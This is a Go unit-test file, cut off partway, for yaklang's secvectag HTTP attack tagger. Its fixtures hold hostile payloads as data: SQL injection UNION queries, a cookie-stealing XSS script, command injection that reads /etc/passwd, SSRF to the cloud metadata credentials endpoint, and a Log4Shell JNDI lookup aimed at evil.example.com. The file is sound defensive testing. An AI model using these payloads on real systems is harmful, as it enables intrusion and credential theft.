package secvectag_test

import (
	"bytes"
	"strings"
	"sync"
	"sync/atomic"
	"testing"

	"github.com/yaklang/yaklang/common/schema"
	"github.com/yaklang/yaklang/common/secvectag"
)

// ---------------------------------------------------------------------------
// fixtures
// ---------------------------------------------------------------------------

func mustTagger(t *testing.T, cfg secvectag.Config) *secvectag.Tagger {
	t.Helper()
	tagger, err := secvectag.NewTagger(cfg)
	if err != nil {
		t.Fatalf("NewTagger: %v", err)
	}
	return tagger
}

func rawRequest(method, target, host string, headers map[string]string, body string) []byte {
	var b strings.Builder
	b.WriteString(method)
	b.WriteByte(' ')
	b.WriteString(target)
	b.WriteString(" HTTP/1.1\r\nHost: ")
	b.WriteString(host)
	b.WriteString("\r\n")
	for k, v := range headers {
		b.WriteString(k)
		b.WriteString(": ")
		b.WriteString(v)
		b.WriteString("\r\n")
	}
	if body != "" {
		b.WriteString("Content-Length: ")
		b.WriteString(itoa(len(body)))
		b.WriteString("\r\n")
	}
	b.WriteString("\r\n")
	b.WriteString(body)
	return []byte(b.String())
}

func rawResponse(status int, contentType, body string) []byte {
	var b strings.Builder
	b.WriteString("HTTP/1.1 ")
	b.WriteString(itoa(status))
	b.WriteString(" OK\r\nContent-Type: ")
	b.WriteString(contentType)
	b.WriteString("\r\nContent-Length: ")
	b.WriteString(itoa(len(body)))
	b.WriteString("\r\n\r\n")
	b.WriteString(body)
	return []byte(b.String())
}

func itoa(i int) string {
	if i == 0 {
		return "0"
	}
	var buf [20]byte
	pos := len(buf)
	for i > 0 {
		pos--
		buf[pos] = byte('0' + i%10)
		i /= 10
	}
	return string(buf[pos:])
}

func hasTag(res secvectag.TagResult, tag string) bool {
	for _, candidate := range res.Tags {
		if candidate == tag {
			return true
		}
	}
	return false
}

func assertTag(t *testing.T, res secvectag.TagResult, tag string) {
	t.Helper()
	if !hasTag(res, tag) {
		t.Fatalf("expected tag %q in %v", tag, res.Tags)
	}
}

func assertNoAttackTags(t *testing.T, res secvectag.TagResult) {
	t.Helper()
	if res.IsAttack || len(res.Tags) != 0 {
		t.Fatalf("expected no attack tags, got tags=%v attack=%v tier=%s primary=%s", res.Tags, res.IsAttack, res.MaxTier, res.PrimaryLabel)
	}
	if res.MaxTier != "T0_Benign" {
		t.Fatalf("expected T0_Benign tier for benign traffic, got %s", res.MaxTier)
	}
}

// ---------------------------------------------------------------------------
// configuration
// ---------------------------------------------------------------------------

func TestNewTagger_ConfigValidation(t *testing.T) {
	if _, err := secvectag.NewTagger(secvectag.Config{MinAttackTier: "T9_Nope"}); err == nil {
		t.Fatal("expected error for invalid MinAttackTier")
	}
	if _, err := secvectag.NewTagger(secvectag.Config{Mode: secvectag.TagMode(99)}); err == nil {
		t.Fatal("expected error for invalid mode")
	}
	// The zero Config is documented as "invalid, use DefaultConfig"; the zero
	// TagMode is ModeFast because that is the cheapest mode.
	// The zero Config only normalizes the fields whose zero value is a sentinel
	// (tier floor + byte bounds); callers must start from DefaultConfig for the
	// recommended behaviour.
	tagger := mustTagger(t, secvectag.Config{})
	got := tagger.Config()
	if got.Mode != secvectag.ModeFast {
		t.Fatalf("zero config maps to ModeFast, got %v", got.Mode)
	}
	if got.MinAttackTier != "T2_Review" {
		t.Fatalf("zero config should normalize MinAttackTier to T2_Review, got %s", got.MinAttackTier)
	}
	if got.MaxReqBytes != secvectag.DefaultMaxPayloadBytes || got.MaxRespBytes != secvectag.DefaultMaxPayloadBytes {
		t.Fatalf("unexpected default byte bounds: %d/%d", got.MaxReqBytes, got.MaxRespBytes)
	}

	recommended := mustTagger(t, secvectag.DefaultConfig()).Config()
	if recommended.Mode != secvectag.ModeBalanced {
		t.Fatalf("DefaultConfig mode should be balanced, got %v", recommended.Mode)
	}
	if !recommended.SkipStaticAssets || !recommended.EnableLongDocScan {
		t.Fatalf("expected static assets + long doc scan enabled by default: %+v", recommended)
	}
	if recommended.EnableRespLongDocScan {
		t.Fatalf("response long doc scan must be opt-in by default: %+v", recommended)
	}
	if recommended.MinAttackTier != "T2_Review" || recommended.IncludeRoleTags || recommended.IncludeColorTags || recommended.EnableEdgeGuard {
		t.Fatalf("unexpected DefaultConfig: %+v", recommended)
	}
}

func TestDefaultTagger_IsSharedAndUsable(t *testing.T) {
	a, err := secvectag.DefaultTagger()
	if err != nil {
		t.Fatalf("DefaultTagger: %v", err)
	}
	b, err := secvectag.DefaultTagger()
	if err != nil {
		t.Fatalf("DefaultTagger: %v", err)
	}
	if a != b {
		t.Fatal("DefaultTagger must return the same instance")
	}
	if a.Generation() == 0 {
		t.Fatal("expected non-zero snapshot generation")
	}
}

// ---------------------------------------------------------------------------
// attack detection
// ---------------------------------------------------------------------------

func TestTagger_AttackDetection(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())

	cases := []struct {
		name        string
		req         []byte
		resp        []byte
		wantTags    []string
		wantCWE     string
		wantPrimary string
	}{
		{
			name: "sqli_union",
			req:  rawRequest("GET", "/api/user?id=1%20union%20select%20username,password%20from%20users--", "a.com", nil, ""),
			resp: rawResponse(200, "application/json",
				`[]`),
			wantTags:    []string{"secvec:sqli"},
			wantCWE:     "CWE-89",
			wantPrimary: "AtkSQLi",
		},
		{
			name:        "xss_script",
			req:         rawRequest("GET", "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", "a.com", nil, ""),
			resp:        rawResponse(200, "text/html", "<html><body>results</body></html>"),
			wantTags:    []string{"secvec:xss"},
			wantCWE:     "CWE-79",
			wantPrimary: "AtkXSS",
		},
		{
			name: "cmdi_body",
			req: rawRequest("POST", "/ping", "a.com",
				map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
				"host=127.0.0.1;cat+/etc/passwd"),
			resp:     rawResponse(200, "text/plain", "root:x:0:0:root:/root:/bin/bash\nuid=0(root) gid=0(root)"),
			wantTags: []string{"secvec:cmdi"},
			wantCWE:  "CWE-78",
		},
		{
			name:        "ssrf_metadata",
			req:         rawRequest("GET", "/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/", "a.com", nil, ""),
			resp:        rawResponse(200, "application/json", `{}`),
			wantTags:    []string{"secvec:ssrf"},
			wantCWE:     "CWE-918",
			wantPrimary: "AtkSSRF",
		},
		{
			name: "log4shell_header",
			req: rawRequest("GET", "/", "a.com", map[string]string{
				"X-Api-Version": "${jndi:ldap://evil.example.com/a}",
			}, ""),
			resp:        rawResponse(200, "text/plain", "ok"),
			wantTags:    []string{"secvec:jndi"},
			wantCWE:     "CWE-917",
			wantPrimary: "AtkJNDI",
		},
		{
			name:        "path_traversal",
			req:         rawRequest("GET", "/download?file=../../../../etc/passwd", "a.com", nil, ""),
			resp:        rawResponse(200, "text/plain", "root:x:0:0:root:/root:/bin/bash"),
			wantTags:    []string{"secvec:path-traversal"},
			wantCWE:     "CWE-22",
			wantPrimary: "AtkPathTraversal",
		},
	}

	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			res := tagger.TagRawHTTP(tc.req, tc.resp, "10.0.0.9", 12.5)
			if !res.IsAttack {
				t.Fatalf("expected attack verdict, tags=%v", res.Tags)
			}
			for _, tag := range tc.wantTags {
				assertTag(t, res, tag)
			}
			if tc.wantCWE != "" {
				if res.PrimaryCWE == "" {
					t.Fatalf("expected primary CWE, got empty (primary=%s)", res.PrimaryLabel)
				}
				if hasTag(res, "secvec:"+tc.wantCWE) {
					t.Fatalf("CWE tag must not be emitted into Tags: %v", res.Tags)
				}
			}
			if tc.wantPrimary != "" && res.PrimaryLabel != tc.wantPrimary {
				t.Fatalf("expected primary label %s, got %s", tc.wantPrimary, res.PrimaryLabel)
			}
			if res.Severity == 0 {
				t.Fatalf("expected non-zero severity for attack, tags=%v", res.Tags)
			}
			if res.MaxTier == "" || res.MaxTier == "T0_Benign" {
				t.Fatalf("expected elevated tier, got %s", res.MaxTier)
			}
			if !strings.HasPrefix(res.MaxTier, "T") {
				t.Fatalf("unexpected tier format %q", res.MaxTier)
			}
			// Risk tier short tags (secvec:T2..T4) must not be emitted into Tags.
			if tierTag := "secvec:" + strings.SplitN(res.MaxTier, "_", 2)[0]; hasTag(res, tierTag) {
				t.Fatalf("tier tag %q must not be emitted into Tags: %v", tierTag, res.Tags)
			}
			if len(res.ParamHits) == 0 {
				t.Fatalf("expected param hits for %s, tags=%v", tc.name, res.Tags)
			}
		})
	}
}

func TestTagger_ResponseCommandEcho(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	req := rawRequest("POST", "/ping", "a.com",
		map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
		"host=127.0.0.1;cat+/etc/passwd")
	resp := rawResponse(200, "text/plain", "root:x:0:0:root:/root:/bin/bash\nuid=0(root) gid=0(root) groups=0(root)")
	res := tagger.TagRawHTTP(req, resp, "", 8)
	assertTag(t, res, "secvec:resp:cmd-echo")
	assertTag(t, res, "secvec:tfc:exploit-succeeded")
	if res.ResponseClass != "RespCmdEcho" {
		t.Fatalf("expected RespCmdEcho, got %s", res.ResponseClass)
	}
	if res.TrafficClass != "TfcExploitSucceeded" {
		t.Fatalf("expected TfcExploitSucceeded, got %s", res.TrafficClass)
	}
	if res.MaxTier != "T4_Critical" {
		t.Fatalf("expected T4_Critical tier for command echo, got %s", res.MaxTier)
	}
}

func TestTagger_SecretLeakResponse(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	req := rawRequest("GET", "/api/config", "a.com", nil, "")
	resp := rawResponse(200, "text/plain", "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n"+
		"AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\nDB_PASSWORD=root\n")
	res := tagger.TagRawHTTP(req, resp, "", 4)
	assertTag(t, res, "secvec:resp:secret-leak")
	if res.ResponseClass != "RespSecretConfigLeak" {
		t.Fatalf("expected RespSecretConfigLeak, got %s", res.ResponseClass)
	}
	if res.PrimaryCWE != "CWE-200" {
		t.Fatalf("expected primary CWE CWE-200, got %s", res.PrimaryCWE)
	}
	if hasTag(res, "secvec:CWE-200") {
		t.Fatalf("CWE tag must not be emitted into Tags: %v", res.Tags)
	}
}

func TestTagger_StackTraceLeakResponse(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	req := rawRequest("GET", "/api/orders?limit=abc", "a.com", nil, "")
	resp := rawResponse(500, "text/html",
		"org.springframework.web.util.NestedServletException: Request processing failed\n"+
			"\tat org.springframework.web.servlet.FrameworkServlet.doGet(FrameworkServlet.java:998)\n"+
			"\tat javax.servlet.http.HttpServlet.service(HttpServlet.java:634)\n"+
			"Caused by: java.sql.SQLSyntaxErrorException: You have an error in your SQL syntax")
	res := tagger.TagRawHTTP(req, resp, "", 12)
	assertTag(t, res, "secvec:resp:stack-trace")
	if res.ResponseClass != "RespStackTraceLeak" {
		t.Fatalf("expected RespStackTraceLeak, got %s", res.ResponseClass)
	}
}

// ---------------------------------------------------------------------------
// noise control
// ---------------------------------------------------------------------------

func TestTagger_BenignTrafficProducesNoTags(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())

	cases := []struct {
		name string
		req  []byte
		resp []byte
	}{
		{
			name: "json_api_list",
			req:  rawRequest("GET", "/api/v1/products?page=2&size=20&sort=price_asc", "shop.example.com", map[string]string{"Accept": "application/json", "Cookie": "session=abc123def456"}, ""),
			resp: rawResponse(200, "application/json", `{"items":[{"id":1,"name":"widget","price":9.99},{"id":2,"name":"gadget","price":19.99}],"total":42,"page":2}`),
		},
		{
			name: "auth_login",
			req: rawRequest("POST", "/login", "a.com", map[string]string{"Content-Type": "application/json"},
				`{"username":"alice","password":"P@ssw0rd!","remember":true}`),
			resp: rawResponse(302, "text/html", ""),
		},
		{
			name: "html_article",
			req:  rawRequest("GET", "/blog/how-to-use-sql-in-your-app", "blog.example.com", map[string]string{"Accept": "text/html"}, ""),
			resp: rawResponse(200, "text/html", "<html><head><title>How to use SQL</title></head><body><article><h1>Using SELECT</h1><p>This article explains how to run <code>SELECT * FROM users</code> in your application safely with prepared statements.</p></article></body></html>"),
		},
		{
			name: "not_found",
			req:  rawRequest("GET", "/index.php", "a.com", nil, ""),
			resp: rawResponse(404, "text/html", "<html><body><h1>Not Found</h1></body></html>"),
		},
		{
			name: "user_profile_update",
			req: rawRequest("PUT", "/api/v1/users/42", "api.example.com",
				map[string]string{"Content-Type": "application/json", "Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9"},
				`{"display_name":"Alice Cooper","email":"alice@example.com","locale":"zh-CN"}`),
			resp: rawResponse(200, "application/json", `{"id":42,"display_name":"Alice Cooper","updated_at":"2024-05-01T10:00:00Z"}`),
		},
	}

	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			res := tagger.TagRawHTTP(tc.req, tc.resp, "10.1.2.3", 33)
			assertNoAttackTags(t, res)
			if res.Skipped {
				t.Fatalf("benign dynamic traffic must not be skipped: %+v", res)
			}
		})
	}
}

func TestTagger_NeverMutatesInput(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	req := rawRequest("GET", "/api/user?id=1%20union%20select%20password%20from%20users", "a.com", nil, "")
	resp := rawResponse(200, "application/json", `[]`)
	reqCopy := append([]byte(nil), req...)
	respCopy := append([]byte(nil), resp...)
	_ = tagger.TagRawHTTP(req, resp, "", 1)
	if !bytes.Equal(req, reqCopy) {
		t.Fatal("TagRawHTTP must not mutate the request buffer")
	}
	if !bytes.Equal(resp, respCopy) {
		t.Fatal("TagRawHTTP must not mutate the response buffer")
	}
}

func TestTagger_DeterministicAndUniqueTags(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	req := rawRequest("POST", "/ping", "a.com",
		map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
		"host=127.0.0.1;cat+/etc/passwd")
	resp := rawResponse(200, "text/plain", "root:x:0:0:root:/root:/bin/bash\nuid=0(root)")

	var first []string
	for i := 0; i < 6; i++ {
		res := tagger.TagRawHTTP(req, resp, "", 5)
		if len(res.Tags) == 0 {
			t.Fatal("expected tags")
		}
		for j := 1; j < len(res.Tags); j++ {
			if res.Tags[j-1] >= res.Tags[j] {
				t.Fatalf("tags must be sorted and unique: %v", res.Tags)
			}
		}
		if i == 0 {
			first = append([]string(nil), res.Tags...)
			continue
		}
		if strings.Join(first, ",") != strings.Join(res.Tags, ",") {
			t.Fatalf("tag output must be deterministic: %v vs %v", first, res.Tags)
		}
	}
}

// ---------------------------------------------------------------------------
// fast paths: static assets, truncation, empty input
// ---------------------------------------------------------------------------

func TestTagger_StaticAssetFastPath(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	targets := []string{
		"/assets/logo.png",
		"/static/site.css",
		"/js/app.min.js",
		"/fonts/inter.woff2",
		"/media/intro.mp4",
		"/download/archive.zip",
	}
	for _, target := range targets {
		res := tagger.TagRawHTTP(
			rawRequest("GET", target, "cdn.example.com", nil, ""),
			rawResponse(200, "text/plain", "whatever"),
			"",
			2,
		)
		if !res.Skipped {
			t.Fatalf("expected static asset %s to be skipped", target)
		}
		if len(res.Tags) != 0 || res.IsAttack {
			t.Fatalf("static asset %s must not be tagged: %v", target, res.Tags)
		}
	}

	// Static suffix served with an error status must still be inspected.
	res := tagger.TagRawHTTP(
		rawRequest("GET", "/assets/logo.png?e=1%20union%20select%20password%20from%20users", "cdn.example.com", nil, ""),
		rawResponse(500, "text/plain", "error"),
		"", 2,
	)
	if res.Skipped {
		t.Fatalf("error responses on asset paths must not be skipped: %+v", res)
	}
}

func TestTagger_SkipStaticAssetsDisabled(t *testing.T) {
	cfg := secvectag.DefaultConfig()
	cfg.SkipStaticAssets = false
	tagger := mustTagger(t, cfg)
	res := tagger.TagRawHTTP(
		rawRequest("GET", "/assets/logo.png", "cdn.example.com", nil, ""),
		rawResponse(200, "image/png", "PNG"),
		"", 1,
	)
	if res.Skipped {
		t.Fatal("SkipStaticAssets=false must not skip static assets")
	}
}

func TestTagger_EmptyInput(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	res := tagger.TagRawHTTP(nil, nil, "", 0)
	if !res.Skipped || res.IsAttack || len(res.Tags) != 0 || res.MaxTier != "T0_Benign" {
		t.Fatalf("unexpected nil-input result: %+v", res)
	}
	res = tagger.TagRawHTTP([]byte("GET / HTTP/1.1\r\n\r\n"), nil, "", 0)
	if res.IsAttack || len(res.Tags) != 0 {
		t.Fatalf("request-only flow must not be tagged: %+v", res)
	}
}

func TestTagger_TruncationBoundsScannedBytes(t *testing.T) {
	cfg := secvectag.DefaultConfig()
	cfg.MaxReqBytes = 8 * 1024
	cfg.MaxRespBytes = 8 * 1024
	tagger := mustTagger(t, cfg)

	prefix := "x"
	reqHead := string(rawRequest("POST", "/api/submit", "a.com",
		map[string]string{"Content-Type": "text/plain"}, ""))
	// Payload sits after the truncation window: it must NOT be scanned.
	farAway := reqHead + strings.Repeat(prefix, 32*1024) + " id=1 union select password from users"
	res := tagger.TagRawHTTP([]byte(farAway), rawResponse(200, "text/plain", "ok"), "", 1)
	assertNoAttackTags(t, res)

	// The same payload inside the window must be caught.
	nearby := reqHead + strings.Repeat(prefix, 1024) + " id=1 union select password from users"
	res = tagger.TagRawHTTP([]byte(nearby), rawResponse(200, "text/plain", "ok"), "", 1)
	if !res.IsAttack {
		t.Fatalf("payload inside the truncation window must be detected, got %+v", res)
	}
}

// ---------------------------------------------------------------------------
// long document localization
// ---------------------------------------------------------------------------

func TestTagger_LongDocumentLocalization(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	prose := strings.Repeat("Lorem ipsum dolor sit amet, consectetur adipiscing elit. Sed do eiusmod tempor incididunt ut labore.\n", 120)
	inject := "\n<h2>notice</h2>\npayload: 1' UNION SELECT username, password FROM users WHERE '1'='1\n"
	body := prose[:len(prose)/2] + inject + prose[len(prose)/2:]
	if len(body) < secvectag.MinLongDocBytes || len(body) > secvectag.MaxLongDocBytes {
		t.Fatalf("fixture body out of long-doc window: %d", len(body))
	}

	// The injection is hidden in the middle of a long *request* body, which is
	// scanned by default (EnableLongDocScan).
	req := rawRequest("POST", "/article", "blog.example.com",
		map[string]string{"Content-Type": "text/html"}, body)
	resp := rawResponse(200, "text/html", "<html><body>ok</body></html>")
	res := tagger.TagRawHTTP(req, resp, "", 10)
	if !res.IsAttack {
		t.Fatalf("expected injection hidden in the middle of a long request body to be found, tags=%v", res.Tags)
	}
	assertTag(t, res, "secvec:sqli")

	foundLocalized := false
	for _, hit := range res.ParamHits {
		if strings.HasPrefix(hit.Name, "request[") && hit.Location == secvectag.LocationBody {
			foundLocalized = true
			if hit.Label != "AtkSQLi" {
				t.Fatalf("unexpected localized label %s", hit.Label)
			}
		}
	}
	if !foundLocalized {
		t.Fatalf("expected a localized body finding, got %+v", res.ParamHits)
	}
}

func TestTagger_LongDocumentResponseScanIsOptIn(t *testing.T) {
	prose := strings.Repeat("Lorem ipsum dolor sit amet, consectetur adipiscing elit. Sed do eiusmod tempor incididunt ut labore.\n", 120)
	inject := "\n<h2>notice</h2>\npayload: 1' UNION SELECT username, password FROM users WHERE '1'='1\n"
	body := prose[:len(prose)/2] + inject + prose[len(prose)/2:]
	if len(body) < secvectag.MinLongDocBytes || len(body) > secvectag.MaxLongDocBytes {
		t.Fatalf("fixture body out of long-doc window: %d", len(body))
	}

	req := rawRequest("GET", "/article?id=7", "blog.example.com", nil, "")
	resp := rawResponse(200, "text/html", body)

	// Default config: response bodies are not document scanned (the response
	// model still runs, but a prose page with an embedded SQL snippet must not
	// produce an attack tag by itself).
	def := mustTagger(t, secvectag.DefaultConfig())
	if res := def.TagRawHTTP(req, resp, "", 10); res.IsAttack {
		t.Fatalf("default config must not document scan response bodies, got %v", res.Tags)
	}

	// Explicit opt-in keeps the recall for offline audits.
	cfg := secvectag.DefaultConfig()
	cfg.EnableRespLongDocScan = true
	if !mustTagger(t, cfg).Config().EnableRespLongDocScan {
		t.Fatal("EnableRespLongDocScan must survive normalization")
	}
	tagger := mustTagger(t, cfg)
	res := tagger.TagRawHTTP(req, resp, "", 10)
	if !res.IsAttack {
		t.Fatalf("EnableRespLongDocScan=true must localize the tail injection, tags=%v", res.Tags)
	}
	assertTag(t, res, "secvec:sqli")

	foundLocalized := false
	for _, hit := range res.ParamHits {
		if strings.HasPrefix(hit.Name, "response[") && hit.Location == secvectag.LocationBody {
			foundLocalized = true
		}
	}
	if !foundLocalized {
		t.Fatalf("expected a localized response finding, got %+v", res.ParamHits)
	}
}

func TestTagger_LongDocumentScanDisabled(t *testing.T) {
	cfg := secvectag.DefaultConfig()
	cfg.EnableLongDocScan = false
	tagger := mustTagger(t, cfg)
	prose := strings.Repeat("Lorem ipsum dolor sit amet, consectetur adipiscing elit.\n", 150)
	body := prose[:len(prose)/2] + "\n1' UNION SELECT username, password FROM users WHERE '1'='1\n" + prose[len(prose)/2:]
	if len(body) < secvectag.MinLongDocBytes {
		t.Fatalf("fixture too small: %d", len(body))
	}
	res := tagger.TagRawHTTP(
		rawRequest("POST", "/article", "blog.example.com", map[string]string{"Content-Type": "text/html"}, body),
		rawResponse(200, "text/html", "<html><body>ok</body></html>"),
		"", 3,
	)
	// The whole body is still a single body parameter, so the parameter model may
	// flag it; what must be gone is the localized request[N:M] document finding.
	for _, hit := range res.ParamHits {
		if strings.HasPrefix(hit.Name, "request[") {
			t.Fatalf("EnableLongDocScan=false must not run AnalyzeDocumentTopN, got hit %+v", hit)
		}
	}
}

// ---------------------------------------------------------------------------
// online allowlist hot update
// ---------------------------------------------------------------------------

func TestTagger_VerifiedAllowlistVetoAndAntiSmuggling(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	onWire := "select%20*%20from%20orders%20where%20status%3D1"
	req := rawRequest("GET", "/report?id="+onWire, "a.com", nil, "")
	resp := rawResponse(200, "application/json", `{"ok":true}`)

	before := tagger.TagRawHTTP(req, resp, "", 3)
	if !before.IsAttack {
		t.Fatalf("expected the business parameter to be flagged before allowlisting, tags=%v", before.Tags)
	}
	assertTag(t, before, "secvec:sqli")

	generation := tagger.Generation()
	if err := tagger.AddVerifiedAllowlist("", []byte(onWire)); err != nil {
		t.Fatalf("AddVerifiedAllowlist: %v", err)
	}
	if tagger.Generation() <= generation {
		t.Fatal("expected snapshot generation to increase after allowlist update")
	}
	if tagger.AllowlistCount() == 0 {
		t.Fatal("expected allowlist entries")
	}

	after := tagger.TagRawHTTP(req, resp, "", 3)
	if after.IsAttack || hasTag(after, "secvec:sqli") {
		t.Fatalf("verified allowlist must veto the attack verdict, got tags=%v", after.Tags)
	}

	// Anti-smuggling: the same verified prefix with an appended exploit must
	// still be detected.
	smuggled := onWire + "%20union%20select%20password%20from%20users"
	res := tagger.TagRawHTTP(
		rawRequest("GET", "/report?id="+smuggled, "a.com", nil, ""),
		resp, "", 3,
	)
	if !res.IsAttack || !hasTag(res, "secvec:sqli") {
		t.Fatalf("anti-smuggling must keep detecting the appended exploit, got tags=%v", res.Tags)
	}
}

func TestTagger_ClearVerifiedAllowlist(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	onWire := "select%20*%20from%20orders%20where%20status%3D1"
	if err := tagger.AddVerifiedAllowlist("", []byte(onWire)); err != nil {
		t.Fatalf("AddVerifiedAllowlist: %v", err)
	}
	if tagger.AllowlistCount() == 0 {
		t.Fatal("expected allowlist entries")
	}
	if err := tagger.ClearVerifiedAllowlist(); err != nil {
		t.Fatalf("ClearVerifiedAllowlist: %v", err)
	}
	if tagger.AllowlistCount() != 0 {
		t.Fatal("expected allowlist to be cleared")
	}
	res := tagger.TagRawHTTP(
		rawRequest("GET", "/report?id="+onWire, "a.com", nil, ""),
		rawResponse(200, "application/json", `{"ok":true}`), "", 3,
	)
	if !res.IsAttack {
		t.Fatalf("cleared allowlist must no longer veto, got %v", res.Tags)
	}
}

// ---------------------------------------------------------------------------
// modes / roles / edge guard
// ---------------------------------------------------------------------------

func TestTagger_ModeFullQuantizedVector(t *testing.T) {
	full := mustTagger(t, secvectag.Config{Mode: secvectag.ModeFull})
	req := rawRequest("GET", "/api/user?id=1%20union%20select%20password%20from%20users", "a.com", nil, "")
	resp := rawResponse(200, "application/json", `[]`)

	res := full.TagRawHTTP(req, resp, "", 3)
	if res.SQ8Vec == nil {
		t.Fatal("ModeFull must fill SQ8Vec")
	}
	if res.ExplainCN == "" {
		t.Fatal("ModeFull must fill ExplainCN for attack hits")
	}
	if !strings.Contains(res.ExplainCN, "MITRE ATT&CK T") {
		t.Fatalf("ModeFull must fold ATT&CK attribution into ExplainCN, got %q", res.ExplainCN)
	}

	balanced := mustTagger(t, secvectag.DefaultConfig())
	res = balanced.TagRawHTTP(req, resp, "", 3)
	if res.SQ8Vec != nil {
		t.Fatal("ModeBalanced must not fill SQ8Vec")
	}

	fast := mustTagger(t, secvectag.Config{Mode: secvectag.ModeFast})
	res = fast.TagRawHTTP(req, resp, "", 3)
	if !res.IsAttack {
		t.Fatal("ModeFast must still detect attacks")
	}
	if res.ExplainCN != "" {
		t.Fatalf("ModeFast must not build explanations, got %q", res.ExplainCN)
	}
}

func TestTagger_IncludeRoleTags(t *testing.T) {
	req := rawRequest("POST", "/login", "a.com", map[string]string{"Content-Type": "application/json"},
		`{"username":"alice","password":"P@ssw0rd!"}`)
	resp := rawResponse(302, "text/html", "")

	without := mustTagger(t, secvectag.DefaultConfig()).TagRawHTTP(req, resp, "", 2)
	assertNoAttackTags(t, without)

	cfg := secvectag.DefaultConfig()
	cfg.IncludeRoleTags = true
	withRoles := mustTagger(t, cfg).TagRawHTTP(req, resp, "", 2)
	if withRoles.RequestClass == "" {
		t.Fatal("expected a request class verdict")
	}
	if !hasTag(withRoles, "secvec:req:login") {
		t.Fatalf("expected secvec:req:login role tag, got %v (class=%s)", withRoles.Tags, withRoles.RequestClass)
	}
	if withRoles.IsAttack {
		t.Fatal("role tags must not turn benign traffic into an attack")
	}

	// Noisy non-surface classes (ReqDataQuery) must not emit role tags.
	queryReq := rawRequest("GET", "/api/v1/products?page=2&size=20", "shop.example.com",
		map[string]string{"Accept": "application/json"}, "")
	queryResp := rawResponse(200, "application/json", `{"items":[],"total":0}`)
	queryRes := mustTagger(t, cfg).TagRawHTTP(queryReq, queryResp, "", 2)
	if hasTag(queryRes, "secvec:req:query") || hasTag(queryRes, "secvec:req:static") {
		t.Fatalf("noisy query/static role tags must not be emitted, got %v (class=%s)", queryRes.Tags, queryRes.RequestClass)
	}
}

func TestTagger_SkipFlowClassModelsAndSkipExplain(t *testing.T) {
	req := rawRequest("POST", "/ping", "a.com",
		map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
		"host=127.0.0.1;cat+/etc/passwd")
	resp := rawResponse(200, "text/plain", "root:x:0:0:root:/root:/bin/bash\nuid=0(root) gid=0(root) groups=0(root)")

	cfg := secvectag.DefaultConfig()
	cfg.Mode = secvectag.ModeFull
	cfg.SkipFlowClassModels = true
	cfg.SkipExplain = true
	res := mustTagger(t, cfg).TagRawHTTP(req, resp, "", 4)
	if !res.IsAttack {
		t.Fatal("SkipFlowClassModels must still detect payload attacks")
	}
	assertTag(t, res, "secvec:cmdi")
	if hasTag(res, "secvec:resp:cmd-echo") || hasTag(res, "secvec:tfc:exploit-succeeded") {
		t.Fatalf("SkipFlowClassModels must suppress whole-flow response/traffic tags, got %v", res.Tags)
	}
	if res.RequestClass != "" || res.ResponseClass != "" || res.TrafficClass != "" {
		t.Fatalf("SkipFlowClassModels must skip whole-flow classifiers, got req=%q resp=%q tfc=%q",
			res.RequestClass, res.ResponseClass, res.TrafficClass)
	}
	if res.ExplainCN != "" || res.SQ8Vec != nil {
		t.Fatalf("SkipExplain must omit ExplainCN and SQ8Vec, got explain=%q sq8=%v", res.ExplainCN, res.SQ8Vec != nil)
	}
}

func TestTagger_IncludeColorTagsOnlyForCritical(t *testing.T) {
	cfg := secvectag.DefaultConfig()
	cfg.IncludeColorTags = true
	tagger := mustTagger(t, cfg)
	res := tagger.TagRawHTTP(
		rawRequest("POST", "/ping", "a.com", map[string]string{"Content-Type": "application/x-www-form-urlencoded"}, "host=127.0.0.1;cat+/etc/passwd"),
		rawResponse(200, "text/plain", "root:x:0:0:root:/root:/bin/bash\nuid=0(root)"),
		"", 3,
	)
	if res.MaxTier != "T4_Critical" {
		t.Skipf("fixture no longer critical: %s", res.MaxTier)
	}
	assertTag(t, res, schema.FLOW_COLOR_RED)
}

func TestTagger_EdgeGuardShortCircuit(t *testing.T) {
	cfg := secvectag.DefaultConfig()
	cfg.EnableEdgeGuard = true
	tagger := mustTagger(t, cfg)

	bomb := strings.Repeat("'; SELECT * FROM users WHERE 1=1 UNION SELECT ${jndi:ldap://x} -- ", 1200)
	req := rawRequest("POST", "/api/x", "a.com", map[string]string{"Content-Type": "text/plain"}, bomb)

	res := tagger.TagRawHTTP(req, rawResponse(200, "text/plain", "ok"), "203.0.113.7", 5)
	if !res.EdgeShortCut {
		t.Fatalf("expected the density bomb to be short-circuited, tags=%v", res.Tags)
	}
	if !res.IsAttack || len(res.Tags) == 0 {
		t.Fatalf("expected attack tags on the bomb request, tags=%v", res.Tags)
	}

	// The quarantined IP is now short-circuited O(1) on the next request.
	next := tagger.TagRawHTTP(
		rawRequest("GET", "/tiny", "a.com", nil, ""),
		rawResponse(200, "text/plain", "ok"), "203.0.113.7", 1,
	)
	if !next.EdgeShortCut || !next.Skipped {
		t.Fatalf("expected quarantined IP to be short-circuited, got %+v", next)
	}

	// Another client is unaffected.
	other := tagger.TagRawHTTP(
		rawRequest("GET", "/api/v1/products?page=1&size=10", "a.com", nil, ""),
